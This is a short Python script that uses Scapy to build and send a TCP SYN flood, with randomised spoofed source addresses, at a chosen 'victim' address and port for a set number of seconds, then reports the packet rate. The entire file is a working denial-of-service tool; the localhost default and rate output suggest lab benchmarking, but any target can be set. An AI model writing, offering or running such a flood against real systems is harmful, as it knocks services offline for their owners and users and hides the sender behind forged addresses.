#!/usr/bin/env python3
import argparse
import random
import time

from scapy.all import IP, TCP, RandIP, RandShort, conf, send


def parse_args():
    parser = argparse.ArgumentParser(description="TCP SYN flood generator based on Scapy")
    parser.add_argument("--dst", default="127.0.0.1", help="victim IPv4 address")
    parser.add_argument("--port", type=int, default=23, help="victim TCP port")
    parser.add_argument("--duration", type=float, default=15.0, help="attack duration, seconds")
    parser.add_argument("--batch", type=int, default=64, help="packets sent per Scapy call")
    return parser.parse_args()


def main():
    args = parse_args()
    conf.verb = 0
    sent = 0
    started = time.monotonic()
    deadline = started + args.duration

    print(
        f"PYTHON SYN FLOOD dst={args.dst}:{args.port} "
        f"duration={args.duration:.1f}s batch={args.batch}",
        flush=True,
    )

    try:
        while time.monotonic() < deadline:
            packets = [
                IP(src=RandIP(), dst=args.dst)
                / TCP(
                    sport=RandShort(),
                    dport=args.port,
                    flags="S",
                    seq=random.getrandbits(32),
                    window=65535,
                )
                for _ in range(args.batch)
            ]
            send(packets, verbose=False)
            sent += len(packets)
    except KeyboardInterrupt:
        print("Interrupted", flush=True)

    elapsed = time.monotonic() - started
    print(f"RESULT python sent={sent} elapsed={elapsed:.3f}s pps={sent / elapsed:.1f}", flush=True)


if __name__ == "__main__":
    main()
